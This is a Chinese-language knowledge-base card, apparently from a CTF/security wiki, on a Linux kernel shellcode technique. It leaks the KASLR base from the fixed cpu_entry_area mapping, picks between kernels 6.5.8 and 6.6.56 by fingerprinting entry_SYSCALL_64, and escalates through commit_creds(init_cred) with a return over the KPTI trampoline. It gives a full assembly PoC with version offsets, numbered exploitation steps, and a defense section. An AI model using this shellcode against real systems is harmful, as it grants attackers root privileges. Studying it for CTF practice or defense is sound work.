---
id: binary-pwn-kernel-cpu-entry-area-kbase-cross-version-shellcode
title: 同一内核 shellcode 跨两个内核版本：cpu_entry_area 固定地址泄 kbase、entry_SYSCALL_64 机器码指纹分版本、commit_creds(init_cred) 后 swapgs_restore 返回用户态
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-shellcode-cpu-entry-area-kaslr-cross-version-dispatch
tags:
- kernel
- pwn
- shellcode
- linux
- x86-64
- kaslr
- kpti
- commit-creds
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1111
  verified_at: '2026-12-13T03:24:32+08:00'
  notes: 已对照原文与全部18张图片核对：python harness双内核AES-ECB交互（vir1输出密钥解vir2输出、dummy检测）、kversion 6.5.8/6.6.56、kernel_shell_read驱动exec_page与init_code寄存器清零（xor rax到rdi/rbp）、main读/proc/kernel_shell后open /flag失败走dummydummydummy分支、cpu_entry_area 0.5TB固定映射表、telescope 0xfffffe0000000004读出内核指针0xffffffff9a208e00、ksymaddr entry_SYSCALL_64及机器码低16位0x0ff3指纹、exp中init_cred/commit_creds/swapgs_restore双版本偏移与add rsp,0x80+mov rbp,[rsp+0x18]+push ret2user链均与卡一致。文章本地运行截图因无真实/flag显示dummy_flag占位，链未在本机打出flag，卡confidence=medium且备注如实，可接受。dedup复核：最相近既有卡为RWX vmalloc用户shellcode执行/Windows kernel shellcode等，均不同场景（cpu_entry_area固定映射跨版本泄kbase+指纹分流为本文独有），判new成立。原文未给受影响版本区间与CVE，未填affected_versions；无sources字段；标题别名正文无比赛名。未验证点：未复跑双内核环境。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-cpu-entry-area-kbase-cross-version-shellcode/
draft: false
kb_aliases:
- cpu_entry_area 泄露内核基址
- 内核 shellcode 跨版本
- entry_SYSCALL_64 指纹
- ENDBR64 识别内核版本
- init_cred 提权
- commit_creds(init_cred)
- 内核 shellcode 恢复 rbp
- swapgs_restore_regs_and_return_to_usermode
---

## 一句话结论

在内核驱动把用户提交的 shellcode 拷进可执行页并清空全部寄存器后执行的场景里，若同一份 shellcode 需在两个不同内核（如 6.5.8 与 6.6.56，KASLR 基址与符号偏移都不同）上都能提权并正常返回用户态：可用不受 KASLR 影响的 `cpu_entry_area` 固定映射里的内核指针减去各版本已知偏移得到 kbase；用 `entry_SYSCALL_64` 起始字节指纹（如是否以 ENDBR64 `f3 0f` 开头）在运行时判定版本，按版本选择 `init_cred`/`commit_creds`/`swapgs_restore_regs_and_return_to_usermode` 偏移；shellcode 返回前恢复被驱动清掉的 `rbp` 与栈布局，经 `commit_creds(init_cred)` 提权后从 KPTI trampoline 干净返回用户态，使外层程序以 root 读取 flag。

## 原理

- **执行环境**：驱动 `kernel_shell_read` 把内置初始化代码（逐条 `xor rax/…/rbp` 清空所有通用寄存器）拷到可执行页，再 `copy_from_user` 用户 shellcode 追加其后并整体 `call` 执行；因此 shellcode 入口所有寄存器为 0，且执行完必须把内核栈/`rbp` 恢复到驱动调用前状态，否则驱动返回路径段错误（原文实测不恢复 rbp 即崩）。
- **KASLR 泄露**：`cpu_entry_area` 是固定在 `0xfffffe0000000000` 的内核映射（不受 KASLR 随机化），其 `+4` 处存放内核 text 指针；读出后减去该版本固定偏移（原文 0x808e00 / 0xa08e00）即得 kbase。
- **跨版本判定**：两个内核 `entry_SYSCALL_64` 的实现不同（是否带 ENDBR64 等），kbase+该符号偏移处 4 字节取低 16 位与 `0x0ff3` 比较即可分流：`f3 0f`（ENDBR64）命中走版本 1，否则走版本 2；两版本分别维护 `entry_SYSCALL_64/init_cred/commit_creds/swapgs_restore` 偏移表。
- **提权与返回**：版本分支内 `rdi = kbase + init_cred`、`rsi = kbase + commit_creds`、`rdx = kbase + swapgs_restore_regs_and_return_to_usermode (+0x16/+0x31)`；`add rsp,0x80; mov rbp,[rsp+0x18]` 恢复 rbp，再 `push 0; push 0; push rdx; push rsi; ret`——ret 进入 `commit_creds(init_cred)`，其返回地址即 rdx，落到 KPTI trampoline，切回用户页表并 iret 回用户态，外层程序随后以 root 打开 `/flag`。
- **为何必须经 trampoline**：KPTI 下内核页表映射不到用户代码，直接换回用户 RIP 会缺页；`swapgs_restore_regs_and_return_to_usermode` 内部完成 `swapgs`、CR3 切换与 `iretq`（同一返回路径原语见既有卡 [[binary-pwn-kernel-kpti-bypass-swapgs-restore-trampoline]]）。

## 触发条件

- 目标内核模块把用户可控 shellcode 放入可执行内存并在内核上下文执行（本题 `/proc/kernel_shell` 接口），且内核开启 KASLR/KPTI。
- 需要同一份 shellcode 在多个内核版本上运行（如外层脚本用两个内核各跑一遍，用第一台的输出作 AES 密钥解第二台的输出），两版本符号偏移不同。
- 模块/驱动执行前清空寄存器，shellcode 无法依赖入口寄存器。

## 利用步骤

1. 读 `0xfffffe0000000004` 取内核指针，按目标版本偏移求 kbase。
2. 读 kbase+`entry_SYSCALL_64` 偏移处 4 字节，取低 16 位与 0x0ff3 比较判定内核版本。
3. 按版本取 `init_cred`、`commit_creds`、`swapgs_restore_regs_and_return_to_usermode` 偏移，组装版本分支。
4. 恢复栈：`add rsp,0x80` 定位到保存区，`mov rbp,[rsp+0x18]` 恢复驱动清掉的 rbp。
5. `push 0; push 0; push <swapgs_restore>; push <commit_creds>; ret`：先执行 `commit_creds(init_cred)`，返回即进入 trampoline。
6. 用户态外层程序随后 `open("/flag")` 成功并以 root 读出。

## PoC

```asm
; 入口寄存器已被驱动清零
mov rbp, rsp
mov rax, 0xfffffe0000000004      ; cpu_entry_area 固定映射
mov r15, qword ptr [rax]
sub r15, 0x808e00                ; 版本1: r15 = kbase
mov rax, 0x800000                ; entry_SYSCALL_64 偏移(版本1)
add rax, r15
mov esi, dword ptr [rax]
and esi, 0xffff
sub esi, 0x0ff3                  ; ENDBR64(f3 0f) 指纹
test esi, esi
jne kernel2
kernel1:                         ; rdi=init_cred, rsi=commit_creds,
                                 ; rdx=swapgs_restore+0x16
    mov rdi, 0xe40320
    add rdi, r15
    mov rsi, 0x000a2ec0
    add rsi, r15
    mov rdx, 0x008015d0
    add rdx, r15
    add rdx, 0x16
    jmp ret2user
kernel2:                         ; 版本2偏移：0xa08e00/0xa00080/0x010405e0/
                                 ; 0x000b0fd0/0x00a01670+0x31
    add r15, 0x808e00
    sub r15, 0xa08e00
    mov rdi, 0x010405e0
    add rdi, r15
    mov rsi, 0x000b0fd0
    add rsi, r15
    mov rdx, 0x00a01670
    add rdx, r15
    add rdx, 0x31
ret2user:
    add rsp, 0x80
    mov rbp, qword ptr [rsp+0x18] ; 恢复被清除的 rbp
    push 0
    push 0
    push rdx                      ; commit_creds 的返回地址=trampoline
    push rsi
    ret                           ; -> commit_creds(init_cred)
```

偏移随内核编译配置变化，需按目标内核重新确定；原文用 pwntools `asm` 汇编后 base64 提交。

## 变体与关联

- 若只需固定版本，可直接用 `/sys/kernel/notes`、`kallsyms`、未初始化栈等泄露 kbase（参见 binary-pwn-kernel-sys-kernel-notes-kaslr-leak）。
- `cpu_entry_area` 固定映射也可用于无随机化地址的内核指针读取，属“找非 KASLR 区域泄基址”思路。
- 返回用户态统一走 KPTI trampoline；不同内核符号偏移即 trampoline 入口 +0x16/+0x31 的差异需实测。

## 检测与防御

- 禁止驱动/模块提供“执行用户提交机器码”的接口；必须执行时用只读参数与受限解释器，禁止 RWX 页。
- 内核开启 KASLR/KPTI/SMEP/SMAP 并限制模块加载；`/proc` 接口隐藏内核指针。
- 监控向可执行内核页写入用户数据的行为（如异常 `set_memory_x`、模块 exec 页）；CTF 环境外此类接口本身即高危。

## 备注

原文两内核版本由调试器 `kversion` 截图确认（6.5.8 / 6.6.56）；文中本地运行截图因测试环境无真实 `/flag`，外层 harness 输出 dummy 占位而未展示最终 flag，shellcode 链本身完整。confidence 定为 medium。
